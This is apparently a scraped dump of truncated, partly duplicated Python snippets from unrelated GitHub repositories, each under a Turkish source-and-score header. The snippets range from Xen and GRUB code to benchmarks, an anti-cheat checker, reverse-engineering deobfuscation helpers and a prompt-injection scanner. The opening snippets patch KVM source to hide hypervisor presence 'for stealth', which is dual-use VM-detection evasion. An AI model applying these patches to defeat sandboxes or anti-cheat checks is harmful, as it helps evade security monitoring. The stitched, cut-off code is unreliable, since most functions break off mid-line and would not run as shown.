        for feature in list(cpu.findall("feature")):
            if feature.get("name") in

# --------------------------------------------------------------------
# KAYNAK: github.com/b33do/poof (puan 504.0)
def patch_kernel_cpuid_c(base_dir):
    """Strip hypervisor presence from CPUID leaves 0x1, 0x40000000-0x400000FF and mask Leaf 7 EDX."""
    path = os.path.join(base_dir, 'arch/x86/kvm/cpuid.c')
    if not os.path.exists(path):
        print(f"[-] {path} not found")
        return
    with open(path, 'r') as f:
        content = f.read()

    # Part 1: Mask CPUID hypervisor bit and hypervisor leaves
    cpuid_patch = """\tu32 orig_eax = eax;
\tkvm_cpuid(vcpu, &eax, &ebx, &ecx, &edx, false);
\t/* --- Hardened KVM: Strip hypervisor presence --- */
\tif (orig_eax == 1) {
\t\tecx &= ~(1 << 31); /* Clear Hypervisor Present bit */
\t}
\tif (orig_eax >= 0x40000000 && orig_eax <= 0x400000FF) {
\t\teax = 0;
\t\tebx = 0;
\t\tecx = 0;
\t\tedx = 0;
\t}"""

    if 'orig_eax' not in content:
        content = content.replace(
            '\tkvm_cpuid(vcpu, &eax, &ebx, &ecx, &edx, false);',

# --------------------------------------------------------------------
# KAYNAK: github.com/b33do/poof (puan 504.0)
def patch_kernel_svm_h(base_dir):
    """Add TSC tracking fields to struct vcpu_svm."""
    # NIKA registers fields in include/linux/kvm_host.h instead of svm.h
    pass


def patch_kernel_svm_c(base_dir):
    """Inject dynamic TSC scaling CPUID exit handler and disable RDTSC/RDTSCP/UD intercepts in svm.c."""
    path = os.path.join(base_dir, 'arch/x86/kvm/svm/svm.c')
    if not os.path.exists(path):
        print(f"[-] {path} not found")
        return
    with open(path, 'r') as f:
        content = f.read()

    # Part 1: Clear RDTSC/RDTSCP and UD_VECTOR intercepts in init_vmcb
    # Clear UD_VECTOR exception intercept
    content = content.replace(
        '\tset_exception_intercept(svm, UD_VECTOR);',
        '\t// set_exception_intercept(svm, UD_VECTOR); /* Clear UD intercept for stealth */\n\tclr_exception_intercept(svm, UD_VECTOR);'
    )
    
    # Clear RDTSC/RDTSCP intercepts

# --------------------------------------------------------------------
# KAYNAK: github.com/b33do/poof (puan 504.0)
def patch_kernel_svm_c(base_dir):
    """Inject dynamic TSC scaling CPUID exit handler and disable RDTSC/RDTSCP/UD intercepts in svm.c."""
    path = os.path.join(base_dir, 'arch/x86/kvm/svm/svm.c')
    if not os.path.exists(path):
        print(f"[-] {path} not found")
        return
    with open(path, 'r') as f:
        content = f.read()

    # Part 1: Clear RDTSC/RDTSCP and UD_VECTOR intercepts in init_vmcb
    # Clear UD_VECTOR exception intercept
    content = content.replace(
        '\tset_exception_intercept(svm, UD_VECTOR);',
        '\t// set_exception_intercept(svm, UD_VECTOR); /* Clear UD intercept for stealth */\n\tclr_exception_intercept(svm, UD_VECTOR);'
    )
    
    # Clear RDTSC/RDTSCP intercepts
    content = content.replace(
        '\tsvm_set_intercept(svm, INTERCEPT_RDTSC);',
        '\tsvm_clr_intercept(svm, INTERCEPT_RDTSC);'
    )
    content = content.replace

# --------------------------------------------------------------------
# KAYNAK: github.com/b33do/poof (puan 504.0)
def patch_kernel_vmx_h(base_dir):
    """Add TSC tracking fields to struct vcpu_vmx."""
    path = os.path.join(base_dir, 'arch/x86/kvm/vmx/vmx.h')
    # Register fields in include/linux/kvm_host.h instead of vmx.h
    pass


def patch_kernel_vmx_c(base_dir):
    """Inject handle_cpuid dynamic scaling exit handler and disable RDTSC/RDTSCP intercepts in vmx.c."""
    path = os.path.join(base_dir, 'arch/x86/kvm/vmx/vmx.c')
    if not os.path.exists(path):
        print(f"[-] {path} not found — skipping VMX code patch")
        return
    with open(path, 'r') as f:
        content = f.read()

    # Part 1: Inject dynamic hardware-level TSC scaling handle_cpuid function
    handlers_code = """/* ── Hardened KVM: Dynamic Hardware TSC Scaling handle_cpuid ── */
static int handle_cpuid(struct kvm_vcpu *vcpu)
{
	vcpu->total_exit_time += 2100; /* Adjust for exit timing penalty */
	u64 tsc = rdtsc

# --------------------------------------------------------------------
# KAYNAK: github.com/tum-dse/wallet-vmpl (puan 493.5)
def load_and_preprocess_data(filename):
    """
    Load data from a CSV file and preprocess it by converting specific columns to float
    and dropping rows with NaN or non-positive values.
    """
    data = pd.read_csv(filename, names=['app', 'func', 'end_timestamp', 'duration'])
    data['end_timestamp'] = pd.to_numeric(data['end_timestamp'], errors='coerce')
    data['duration'] = pd.to_numeric(data['duration'], errors='coerce')
    data = data[(data['end_timestamp'] >= 0) & (data['duration'] > 0)]
    data['event_id'] = data['app'] + "_" + data['func']
    return data

def scale_data(data):
    """
    Scale the 'end_timestamp' and 'duration' columns of the data.
    """
    timestamp_scaler = MinMaxScaler()
    duration_scaler = MinMaxScaler()
    data['scaled_end_timestamp'] = timestamp_scaler.fit_transform(data[['end_timestamp']])
    data['scaled_duration'] = duration_scaler.fi

# --------------------------------------------------------------------
# KAYNAK: github.com/tum-dse/wallet-vmpl (puan 493.5)
def spawn_qemu(cmd, path):
    with TemporaryDirectory() as tempdir:
        log = open(path, "w")
        #bpf = subprocess.Popen(["sudo",
        #    "bpftrace", "boot_time_eval.bt"],
         #                      stdout=log, stderr=log, cwd="../CVM_eval/benchmarks/boottime")
        #print("Starting VM")
        start_time = time.time_ns()
        p = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        time.sleep(30)
        if p.poll():
            print("STDOUT:", p.stdout.read())
            print("STDERR:", p.stderr.read())
            return
        #print("Stopping VM")
        p.kill()
        #bpf.kill()
        log.close()
        time.sleep(10)
        parse_result(start_time, path)
        if p.poll():
            return
        else:
            print("Failed to stop VM")
            return

def run_vm(vm="amd", mem=2, path="/tmp/testout"):

# --------------------------------------------------------------------
# KAYNAK: github.com/tum-dse/wallet-vmpl (puan 493.5)
def load_and_process_data():
    """Load and process data from all variants and benchmarks"""
    data = []
    
    # Find common benchmarks across all variants
    common_benchmarks = set()
    first = True
    for variant in VARIANTS:
        variant_path = Path(f"./results/{variant}")
        if not variant_path.exists():
            print(f"Variant path {variant_path} not found")
            exit()
            
        current_benchmarks = set()
        for bench in BENCHMARKS:
            result_path = variant_path / bench / "perf-cost" / "result.csv"
            if result_path.exists():
                current_benchmarks.add(bench)
            else:
                print(f"[WARN] Result path {result_path} not found")
        
        # Preserve only the benchmarks that all the variants have in common
        if first:
            common_benchmarks = current_benchmarks

# --------------------------------------------------------------------
# KAYNAK: github.com/tum-dse/wallet-vmpl (puan 493.5)
def process_request():

    data = request.json
    data = pickle.dumps(data)

    begin = None
    end = None
    ret = None
    with wallet.Wallet() as w:
        print(f"trying to execute trustlet {int(os.environ['TRUSTLET'])} with {len(data)} output size.")
        trustlet = wallet.Trustlet(int(os.environ['TRUSTLET']))
        output_len = 36000 # 35571 -> 36000 for benchmark 110
        trustlet.invoke_trustlet_bin("", 0)
        begin = datetime.datetime.now()
        trustlet.invoke_trustlet_bin(data, 0)
        end = datetime.datetime.now()
        ret = trustlet.invoke_trustlet_bin("", output_len)
        # print(f"ret: {ret}")
        ret = pickle.loads(ret)

    return {
        "begin": begin.strftime("%s.%f"),
        "end": end.strftime("%s.%f"),
        "request_id": str(uuid.uuid4()),
        "is_cold": False,
        "result": {"output": ret},
    }


run(host="0.0.0.0"

# --------------------------------------------------------------------
# KAYNAK: github.com/thorcollective/hearth (puan 491.0)
def _process(path: Path, classify, candidates_for, write: bool) -> dict:
    text = path.read_text(encoding="utf-8")
    post = frontmatter.loads(text)
    meta = post.metadata
    hunt_id = str(meta.get("id") or path.stem)
    result: dict = {"id": hunt_id, "file": str(path)}
    if not meta:
        return {**result, "skipped": "no frontmatter"}
    if meta.get("data_source_categories"):
        return {**result, "skipped": "already set"}

    candidates = candidates_for(list(meta.get("techniques") or []))
    result["candidates"] = candidates
    try:
        cats, rationale = classify(meta, post.content, candidates)
        new_text = insert_categories(text, cats)
    except Exception as e:  # report and continue; nothing is written
        return {**result, "error": f"{type(e).__name__}: {e}"}
    result.update(categories=cats, rationale=rationale)

    if write:
        path.write_

# --------------------------------------------------------------------
# KAYNAK: github.com/thorcollective/hearth (puan 491.0)
def scan_and_update_hunts(conn, hunt_directories, verbose=True):
    """
    Scan hunt directories and update the database.
    Only processes new or modified files.
    """
    processed = 0
    added = 0
    updated = 0
    skipped = 0
    errors = 0

    for directory_name in hunt_directories:
        directory_path = Path(directory_name)
        if not directory_path.exists():
            if verbose:
                print(f"⚠️  Directory {directory_name} not found, skipping...")
            continue

        hunt_files = list(directory_path.glob("*.md"))
        if verbose:
            print(f"📁 Scanning {directory_name}/ ({len(hunt_files)} files)...")

        for hunt_file in hunt_files:
            if hunt_file.name in SKIP_FILENAMES:
                continue
            try:
                # Calculate current file hash
                current_hash = get_file_hash(hunt_file)

# --------------------------------------------------------------------
# KAYNAK: github.com/thorcollective/hearth (puan 491.0)
def scan_text(path: str, text: str) -> list[Finding]:
    findings: list[Finding] = []
    for n, line in enumerate(text.splitlines(), 1):
        hidden = sorted({f"U+{ord(c):04X}" for c in HIDDEN.findall(line)})
        if hidden:
            findings.append(
                Finding(path, n, "hidden characters " + ", ".join(hidden[:5]), "")
            )
        for reason, pat in PATTERNS:
            m = pat.search(line)
            if m:
                findings.append(Finding(path, n, reason, m.group(0)[:80]))
    return findings


def changed_hunt_files(base: str) -> list[Path]:
    out = subprocess.run(
        [
            "git",
            "diff",
            "--name-only",
            "--diff-filter=AM",
            f"{base}...HEAD",
            "--",
            *HUNT_DIRS,
        ],
        check=True,
        capture_output=True,
        text=True,
    ).stdout
    retur

# --------------------------------------------------------------------
# KAYNAK: github.com/thorcollective/hearth (puan 491.0)
def _escape_data(s: str) -> str:
    """GitHub workflow-command message escaping, so hunt text can't start a new command."""
    return s.replace("%", "%25").replace("\r", "%0D").replace("\n", "%0A")


def _escape_property(s: str) -> str:
    return _escape_data(s).replace(":", "%3A").replace(",", "%2C")


def main(argv: list[str]) -> int:
    if argv[:1] == ["--all"]:
        files = all_hunt_files()
    elif argv:
        files = [Path(a) for a in argv]
    else:
        files = changed_hunt_files(os.environ.get("BASE_REF") or "origin/main")

    findings = [
        f for p in files for f in scan_text(str(p), p.read_text(encoding="utf-8"))
    ]
    reviewed = os.environ.get("INJECTION_REVIEWED", "").lower() == "true"
    level = "warning" if reviewed else "error"
    in_actions = os.environ.get("GITHUB_ACTIONS") == "true"

    for f in findings:
        msg = f.reason + (f": {f.excer

# --------------------------------------------------------------------
# KAYNAK: github.com/thorcollective/hearth (puan 491.0)
def _escape_property(s: str) -> str:
    return _escape_data(s).replace(":", "%3A").replace(",", "%2C")


def main(argv: list[str]) -> int:
    if argv[:1] == ["--all"]:
        files = all_hunt_files()
    elif argv:
        files = [Path(a) for a in argv]
    else:
        files = changed_hunt_files(os.environ.get("BASE_REF") or "origin/main")

    findings = [
        f for p in files for f in scan_text(str(p), p.read_text(encoding="utf-8"))
    ]
    reviewed = os.environ.get("INJECTION_REVIEWED", "").lower() == "true"
    level = "warning" if reviewed else "error"
    in_actions = os.environ.get("GITHUB_ACTIONS") == "true"

    for f in findings:
        msg = f.reason + (f": {f.excerpt!r}" if f.excerpt else "")
        if in_actions:
            print(
                f"::{level} file={_escape_property(f.path)},line={f.line},title=Possible prompt injection::{_escape_data(msg)}"

# --------------------------------------------------------------------
# KAYNAK: github.com/thorcollective/hearth (puan 491.0)
def check_duplicates_for_new_submission(new_hunt_content: str, new_hunt_filename: str) -> str:
    """Public entry point. Returns the markdown comment body."""
    print("🔍 Starting duplicate detection...")

    new_info = extract_hunt_info(new_hunt_content, new_hunt_filename, new_hunt_filename)
    if not new_info:
        return "⚠️ Could not extract hypothesis from submission — manual review recommended."

    existing = load_existing_hunts()
    existing = [h for h in existing if h["filename"] != new_hunt_filename]
    print(f"📚 Comparing against {len(existing)} existing hunts.")

    if not existing:
        return "✅ No existing hunts to compare against — this is the first submission."

    try:
        matches = rank_with_claude(new_info, existing)
    except Exception as exc:
        print(f"❌ Claude call failed: {exc}")
        return "⚠️ Duplicate detection ran but produced no

# --------------------------------------------------------------------
# KAYNAK: github.com/wennyel/clone (puan 482.0)
def get_hwid() -> str:
    """
    Gera um HWID único baseado em informações do sistema.
    """
    import uuid
    return str(uuid.getnode())

def check_forbidden_processes():
    forbidden = ["cheatengine.exe", "wpepro.exe"]
    hwid = get_hwid()
    for proc in psutil.process_iter(['name']):
        try:
            if proc.info['name'] and proc.info['name'].lower() in forbidden:
                print(f"Processo proibido detectado: {proc.info['name']}")
                requests.post(f"{SERVER_URL}/ban", json={"hwid": hwid, "reason": "Cheat tool detected"})
        except (psutil.NoSuchProcess, psutil.AccessDenied):
            continue

def packet_callback(packet):
    """
    Callback para análise de pacotes capturados.
    Detecta possíveis edições de pacotes (exemplo simples).
    """
    if packet.haslayer(TCP):
        tcp_layer = packet.getlayer(TCP)
        # Exemplo: detectar

# --------------------------------------------------------------------
# KAYNAK: github.com/wennyel/clone (puan 482.0)
def check_forbidden_processes():
    forbidden = ["cheatengine.exe", "wpepro.exe"]
    hwid = get_hwid()
    for proc in psutil.process_iter(['name']):
        try:
            if proc.info['name'] and proc.info['name'].lower() in forbidden:
                print(f"Processo proibido detectado: {proc.info['name']}")
                requests.post(f"{SERVER_URL}/ban", json={"hwid": hwid, "reason": "Cheat tool detected"})
        except (psutil.NoSuchProcess, psutil.AccessDenied):
            continue

def packet_callback(packet):
    """
    Callback para análise de pacotes capturados.
    Detecta possíveis edições de pacotes (exemplo simples).
    """
    if packet.haslayer(TCP):
        tcp_layer = packet.getlayer(TCP)
        # Exemplo: detectar pacotes com flags suspeitas
        if tcp_layer.flags & 0x02 and tcp_layer.flags & 0x10:  # SYN+ACK flags juntos podem ser suspeitos

# --------------------------------------------------------------------
# KAYNAK: github.com/0xeb/vibe-re (puan 480.5)
def scan_for_encrypted_blobs(image_data: bytes, is_pe: bool = False,
                              pe_data: bytes = None, min_len: int = 3,
                              max_len: int = 256) -> list:
    """Scan image for potential encrypted string blobs.

    Heuristic: look for short sequences where decryption produces printable ASCII.
    Scans .rdata-like regions for 2-byte key prefix + encrypted data that decrypts
    to printable ASCII strings of at least min_len characters.
    """
    results = []
    scan_data = image_data

    # For PE files, find .rdata section bounds
    sections = []
    if is_pe and pe_data and pe_data[:2] == b'MZ':
        e_lfanew = struct.unpack_from('<I', pe_data, 0x3C)[0]
        num_secs = struct.unpack_from('<H', pe_data, e_lfanew + 6)[0]
        opt_size = struct.unpack_from('<H', pe_data, e_lfanew + 20)[0]
        sec_start = e_lfanew + 24 + opt_siz

# --------------------------------------------------------------------
# KAYNAK: github.com/0xeb/vibe-re (puan 480.5)
def strip_ida_artifacts(code):
    """Strip IDA address prefixes and artifacts from decompiled code."""
    lines = code.split("\n")
    clean = []
    for line in lines:
        # Remove /* 180001234 */ prefixes
        line = re.sub(r'/\*\s*[0-9A-Fa-f]+\s*\*/', '', line)
        # Remove /*          */ empty prefixes
        line = re.sub(r'/\*\s+\*/', '', line)
        # Remove [lv:N] hints
        line = re.sub(r'\s*\[lv:\d+\]', '', line)
        clean.append(line)
    return "\n".join(clean)


def assemble_c_file(blob_num, name, functions):
    """Assemble a clean .c file from decompiled functions."""
    parts = []
    parts.append(f"/* blob_{blob_num}_{name}.c")
    parts.append(f" * ScatterBrain plugin: {name}")
    parts.append(f" * {len(functions)} functions")
    parts.append(f" * Auto-generated from IDA decompilation")
    parts.append(f" */\n")

    for addr, fname, size, co

# --------------------------------------------------------------------
# KAYNAK: github.com/0xeb/vibe-re (puan 480.5)
def check_opaque_predicate(code: bytes, offset: int) -> bool:
    """
    At `offset` in `code`, check if the 5-byte opaque predicate pattern exists:
      [Jcc +3] [complement_Jcc +1] [E8|E9]
    """
    if offset + 5 > len(code):
        return False

    b0 = code[offset]      # first Jcc opcode
    d0 = code[offset + 1]  # displacement = 0x03
    b1 = code[offset + 2]  # second Jcc opcode
    d1 = code[offset + 3]  # displacement = 0x01
    junk = code[offset + 4]  # E8 or E9

    return (
        is_short_jcc_byte(b0)
        and d0 == 0x03
        and are_complementary(b0, b1)
        and d1 == 0x01
        and junk in (0xE8, 0xE9)
    )


# ---------------------------------------------------------------------------
# Capstone linear sweep
# ---------------------------------------------------------------------------

# Mapping Jcc opcodes to mnemonics for display
JCC_NAMES = {

# --------------------------------------------------------------------
# KAYNAK: github.com/0xeb/vibe-re (puan 480.5)
def gen_patches(opaques):
    """Generate idasql SQL UPDATE statements to NOP out each opaque predicate."""
    stmts = []
    for va, raw_bytes in opaques:
        for i in range(len(raw_bytes)):
            stmts.append(
                f"UPDATE bytes SET value = 0x90 WHERE address = 0x{va + i:X};"
            )
    return stmts


def gen_patch_batch(opaques, server_url: str):
    """Generate a single batch SQL that patches all opaques via patch_byte()."""
    calls = []
    for va, raw_bytes in opaques:
        for i in range(len(raw_bytes)):
            calls.append(f"patch_byte(0x{va + i:X}, 0x90)")
    # Use a SELECT with all patch_byte calls joined
    # idasql supports multiple statements, so just issue them individually
    return [f"SELECT {c};" for c in calls]


def apply_patches(opaques, server_url: str):
    """Apply NOP patches to IDA via idasql HTTP server."""
    url = se

# --------------------------------------------------------------------
# KAYNAK: github.com/0xeb/vibe-re (puan 480.5)
def gen_patch_batch(opaques, server_url: str):
    """Generate a single batch SQL that patches all opaques via patch_byte()."""
    calls = []
    for va, raw_bytes in opaques:
        for i in range(len(raw_bytes)):
            calls.append(f"patch_byte(0x{va + i:X}, 0x90)")
    # Use a SELECT with all patch_byte calls joined
    # idasql supports multiple statements, so just issue them individually
    return [f"SELECT {c};" for c in calls]


def apply_patches(opaques, server_url: str):
    """Apply NOP patches to IDA via idasql HTTP server."""
    url = server_url.rstrip("/") + "/query"
    patched = 0
    errors = 0

    for va, raw_bytes in opaques:
        for i in range(len(raw_bytes)):
            addr = va + i
            sql = f"SELECT patch_byte(0x{addr:X}, 0x90);"
            try:
                resp = requests.post(url, data=sql, timeout=5)
                result = resp.jso

# --------------------------------------------------------------------
# KAYNAK: github.com/0xeb/vibe-re (puan 480.5)
def apply_patches(opaques, server_url: str):
    """Apply NOP patches to IDA via idasql HTTP server."""
    url = server_url.rstrip("/") + "/query"
    patched = 0
    errors = 0

    for va, raw_bytes in opaques:
        for i in range(len(raw_bytes)):
            addr = va + i
            sql = f"SELECT patch_byte(0x{addr:X}, 0x90);"
            try:
                resp = requests.post(url, data=sql, timeout=5)
                result = resp.json() if resp.status_code == 200 else {}
                if resp.status_code == 200 and result.get("success"):
                    patched += 1
                else:
                    print(
                        f"[!] Patch at 0x{addr:X} returned HTTP {resp.status_code}: {resp.text}",
                        file=sys.stderr,
                    )
                    errors += 1
            except requests.RequestException as e:

# --------------------------------------------------------------------
# KAYNAK: github.com/jinho10/unicache (puan 459.5)
def get_disk(self):
        return self._disk
    def set_disk(self, val):
        val = val.replace("(", "").replace(")", "")
        self._disk = int(val[2:])
    disk = property(get_disk, set_disk)

    def get_part(self):
        return self._part
    def set_part(self, val):
        if val is None:
            self._part = val
            return
        val = val.replace("(", "").replace(")", "")
        if val[:5] == "msdos":
            val = val[5:]
        self._part = int(val)
    part = property(get_part, set_part)

class _GrubImage(object):
    def __init__(self, title, lines):
        self.reset(lines)
        self.title = title.strip()

    def __repr__(self):
        return ("title: %s\n" 
                "  root: %s\n"
                "  kernel: %s\n"
                "  args: %s\n"
                "  initrd: %s\n" %(self.title, self.root, self.kernel,

# --------------------------------------------------------------------
# KAYNAK: github.com/jinho10/unicache (puan 459.5)
def set_disk(self, val):
        val = val.replace("(", "").replace(")", "")
        self._disk = int(val[2:])
    disk = property(get_disk, set_disk)

    def get_part(self):
        return self._part
    def set_part(self, val):
        if val is None:
            self._part = val
            return
        val = val.replace("(", "").replace(")", "")
        if val[:5] == "msdos":
            val = val[5:]
        self._part = int(val)
    part = property(get_part, set_part)

class _GrubImage(object):
    def __init__(self, title, lines):
        self.reset(lines)
        self.title = title.strip()

    def __repr__(self):
        return ("title: %s\n" 
                "  root: %s\n"
                "  kernel: %s\n"
                "  args: %s\n"
                "  initrd: %s\n" %(self.title, self.root, self.kernel,
                                   self.args, self.initrd))
    de

# --------------------------------------------------------------------
# KAYNAK: github.com/jinho10/unicache (puan 459.5)
def checkPassword(self, password):
        # Always allow if no password defined in grub.conf
        if not self.hasPassword():
            return True

        pwd = getattr(self, 'password').split()

        # We check whether password is in MD5 hash for comparison
        if pwd[0] == '--md5':
            try:
                import crypt
                if crypt.crypt(password, pwd[1]) == pwd[1]:
                    return True
            except Exception, e:
                self.passExc = "Can't verify password: %s" % str(e)
                return False

        # ... and if not, we compare it as a plain text
        if pwd[0] == password:
            return True

        return False

    def set(self, line):
        (com, arg) = grub_exact_split(line, 2)
        if self.commands.has_key(com):
            if self.commands[com] is not None:
                setattr(self, self.c

# --------------------------------------------------------------------
# KAYNAK: github.com/jinho10/unicache (puan 459.5)
def checkpoint(self):
        os.write(self.cpwfd, '1')

    def _wrthread(self):
        while True:
            r, o, e = select.select((self.rfd, self.cprfd), (), ())
            if self.rfd in r:
                data = os.read(self.rfd, 256 * 1024)
                if not data:
                    break
                self.fd.write(data)
            if self.cprfd in r:
                junk = os.read(self.cprfd, 1)
                self.round += 1
                self.fd = file('%s.%d' % (self.path, self.round), 'wb')
                self.proxy(self.fd)

class MigrationSocket(_proxy):
    def __init__(self, address):
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.connect(address)

        sock.send("receive\n")
        sock.recv(80)

        fd = os.fdopen(sock.fileno(), 'w+')

        self.sock = sock
        super(MigrationSocket, self).__init__(fd)

# --------------------------------------------------------------------
# KAYNAK: github.com/jinho10/unicache (puan 459.5)
def checkpid(pid):
    """return True if pid is live"""
    try:
        os.kill(pid, 0)
        return True
    except OSError:
        return False

def runcmd(args, cwd=None):
    # TODO: stdin handling
    if type(args) == str:
        args = args.split(' ')
    try:
        proc = subprocess.Popen(args, stdout=subprocess.PIPE,
                                stderr=subprocess.PIPE, close_fds=True,
                                cwd=cwd)
        stdout = proc.stdout.read()
        stderr = proc.stderr.read()
        proc.wait()
        if proc.returncode:
            print ' '.join(args)
            errmsg = stderr.strip()
            print errmsg
            raise PipeException('%s failed (errmsg: %s)' % (args[0], errmsg),
                                proc.returncode)
        return stdout
    except (OSError, IOError), inst:
        raise PipeException('could not run %s' % args

# --------------------------------------------------------------------
# KAYNAK: github.com/jinho10/unicache (puan 459.5)
def modprobe(modname):
    """attempt to load kernel module modname"""
    try:
        runcmd(['modprobe', '-q', modname])
        return True
    except PipeException:
        return False

# --------------------------------------------------------------------
# KAYNAK: github.com/jeffchao/xen-3.3-tcg (puan 457.0)
def get_disk(self):
        return self._disk
    def set_disk(self, val):
        val = val.replace("(", "").replace(")", "")
        self._disk = int(val[2:])
    disk = property(get_disk, set_disk)

    def get_part(self):
        return self._part
    def set_part(self, val):
        if val is None:
            self._part = val
            return
        val = val.replace("(", "").replace(")", "")
        self._part = int(val)
    part = property(get_part, set_part)

class GrubImage(object):
    def __init__(self, lines):
        self.reset(lines)

    def __repr__(self):
        return ("title: %s\n" 
                "  root: %s\n"
                "  kernel: %s\n"
                "  args: %s\n"
                "  initrd: %s\n" %(self.title, self.root, self.kernel,
                                   self.args, self.initrd))

    def reset(self, lines):
        self._root = self._

# --------------------------------------------------------------------
# KAYNAK: github.com/jeffchao/xen-3.3-tcg (puan 457.0)
def set_disk(self, val):
        val = val.replace("(", "").replace(")", "")
        self._disk = int(val[2:])
    disk = property(get_disk, set_disk)

    def get_part(self):
        return self._part
    def set_part(self, val):
        if val is None:
            self._part = val
            return
        val = val.replace("(", "").replace(")", "")
        self._part = int(val)
    part = property(get_part, set_part)

class GrubImage(object):
    def __init__(self, lines):
        self.reset(lines)

    def __repr__(self):
        return ("title: %s\n" 
                "  root: %s\n"
                "  kernel: %s\n"
                "  args: %s\n"
                "  initrd: %s\n" %(self.title, self.root, self.kernel,
                                   self.args, self.initrd))

    def reset(self, lines):
        self._root = self._initrd = self._kernel = self._args = None

# --------------------------------------------------------------------
# KAYNAK: github.com/jeffchao/xen-3.3-tcg (puan 457.0)
def hyperthreadFormatter( threads ):
    try:
        if int( threads ) > 1:
            return "Yes"
        else:
            return "No"
    except:
        return "No"

# --------------------------------------------------------------------
# KAYNAK: github.com/jeffchao/xen-3.3-tcg (puan 457.0)
def __do_update_version_check(self, acmpol_new):
        acmpol_old = self

        now_vers    = acmpol_old.policy_dom_get_hdr_item("Version")
        now_name    = acmpol_old.policy_dom_get_hdr_item("PolicyName")
        req_oldvers = acmpol_new.policy_dom_get_frompol_item("Version")
        req_oldname = acmpol_new.policy_dom_get_frompol_item("PolicyName")

        if now_vers == "" or \
           now_vers != req_oldvers or \
           now_name != req_oldname:
            log.info("Policy rejected: %s != %s or %s != %s" % \
                     (now_vers,req_oldvers,now_name,req_oldname))
            return -xsconstants.XSERR_VERSION_PREVENTS_UPDATE

        if not self.isVersionUpdate(acmpol_new):
            log.info("Policy rejected since new version is not an update.")
            return -xsconstants.XSERR_VERSION_PREVENTS_UPDATE

        return xsconstants.XSERR_SUCCESS

# --------------------------------------------------------------------
# KAYNAK: github.com/jeffchao/xen-3.3-tcg (puan 457.0)
def set_vm_bootlabel(self, vm_label, remove=False):
        parms="<>"
        if vm_label != "":
            ssidref = self.vmlabel_to_ssidref(vm_label)
            if ssidref == xsconstants.INVALID_SSIDREF:
                return -xsconstants.XSERR_BAD_LABEL
            parms = "0x%08x:%s:%s:%s" % \
                        (ssidref, xsconstants.ACM_POLICY_ID, \
                         self.get_name(),vm_label)
        else:
            ssidref = 0 #Identifier for removal

        if remove == True:
            parms = "<>"

        try:
            def_title = bootloader.get_default_title()
            bootloader.set_kernel_attval(def_title, "ssidref", parms)
        except:
            return -xsconstants.XSERR_GENERAL_FAILURE
        return ssidref

    #
    # Utility functions related to the policy's files
    #
    def get_filename(self, postfix, prefix=None, dotted=False):

# --------------------------------------------------------------------
# KAYNAK: github.com/jeffchao/xen-3.3-tcg (puan 457.0)
def policy_get_virtualmachinelabel_names(self):
        strings = []
        node = self.dom_get_node("SecurityLabelTemplate/SubjectLabels")
        if node:
            i = 0
            while i < len(node.childNodes):
                if node.childNodes[i].nodeName == "VirtualMachineLabel":
                    name = self.policy_dom_get(node.childNodes[i], "Name")
                    if len(name.childNodes) > 0:
                        strings.append(name.childNodes[0].nodeValue)
                i += 1
        return strings

    def policy_sort_virtualmachinelabel_names(self, vmnames):
        bootstrap = self.policy_get_bootstrap_vmlabel()
        if bootstrap not in vmnames:
            raise SecurityError(-xsconstants.XSERR_POLICY_INCONSISTENT)
        vmnames.remove(bootstrap)
        vmnames.sort()
        vmnames.insert(0, bootstrap)
        if ACM_LABEL_UNLABELED in vmnames:

# --------------------------------------------------------------------
# KAYNAK: github.com/misakano7545/opensyspreptool (puan 449.5)
def check(name: str, condition: bool, detail: str = "") -> bool:
    """记录一条断言。condition 为 False 时计入失败。"""
    global _checks
    _checks += 1
    if condition:
        _say(f"  PASS  {name}" + (f"  ({detail})" if detail else ""))
    else:
        _say(f"  FAIL  {name}" + (f"  ({detail})" if detail else ""))
        _failures.append(name)
    return condition


def section(title: str) -> None:
    _say("")
    _say(f"[{title}]")


def load_report(path: str) -> dict:
    with open(path, "rb") as handle:
        raw = handle.read()
    # ospt 以 UTF-8 写出；BOM 容忍
    text = raw.decode("utf-8-sig")
    return json.loads(text)


def cmd_ver() -> str | None:
    """`cmd /c ver` 输出形如 Microsoft Windows [Version 10.0.26100.6899]。
    中文系统上是 [版本 10.0.26200.9711]，所以只认方括号里的版本号，不认英文单词。
    """
    try:
        completed = subprocess.run(
            ["cmd", "/c", "ver"],
            capture_output=Tru

# --------------------------------------------------------------------
# KAYNAK: github.com/misakano7545/opensyspreptool (puan 449.5)
def check(name: str, ok: bool, detail: str = "") -> bool:
    global _checks
    _checks += 1
    if ok:
        _say(f"  PASS  {name}")
    else:
        _say(f"  FAIL  {name}" + (f"  [{detail}]" if detail else ""))
        _failures.append(name)
    return ok


def run(args: list[str]) -> tuple[int, str]:
    completed = subprocess.run(args, capture_output=True, timeout=300, check=False)
    return completed.returncode, (completed.stdout + completed.stderr).decode("utf-8", "replace")


def system32(name: str) -> str:
    root = os.environ.get("SystemRoot", r"C:\Windows")
    return os.path.join(root, "System32", name)


def task(phase: str, target: str, arguments: str, wait_mode: str, wait_seconds: int = 0,
         timeout_action: str = "continue") -> dict:
    return {
        "phase": phase,
        "type": "run",
        "target": target,
        "arguments": arguments,
        "wi

# --------------------------------------------------------------------
# KAYNAK: github.com/misakano7545/opensyspreptool (puan 449.5)
def check(name: str, ok: bool, detail: str = "") -> bool:
    global _checks
    _checks += 1
    if ok:
        _say(f"  PASS  {name}")
    else:
        _say(f"  FAIL  {name}" + (f"  [{detail}]" if detail else ""))
        _failures.append(name)
    return ok


def run(args: list[str], timeout: int = 180) -> tuple[int, str]:
    completed = subprocess.run(args, capture_output=True, timeout=timeout, check=False)
    return completed.returncode, (completed.stdout + completed.stderr).decode("utf-8", "replace")


def md5_of(path: str) -> str:
    """用系统 certutil 独立算 MD5，与 osptd 内部的实现交叉验证。"""
    completed = subprocess.run(["certutil", "-hashfile", path, "MD5"], capture_output=True, check=False)
    text = completed.stdout.decode("mbcs", "replace")
    for line in text.splitlines():
        token = line.replace(" ", "").strip()
        if len(token) == 32 and all(c in "0123456789abcdefABCDE

# --------------------------------------------------------------------
# KAYNAK: github.com/misakano7545/opensyspreptool (puan 449.5)
def check(name: str, ok: bool, detail: str = "") -> bool:
    global _checks
    _checks += 1
    if ok:
        _say(f"  PASS  {name}")
    else:
        _say(f"  FAIL  {name}" + (f"  [{detail}]" if detail else ""))
        _failures.append(name)
    return ok


def run(args: list[str], timeout: int = 180) -> tuple[int, str]:
    completed = subprocess.run(args, capture_output=True, timeout=timeout, check=False)
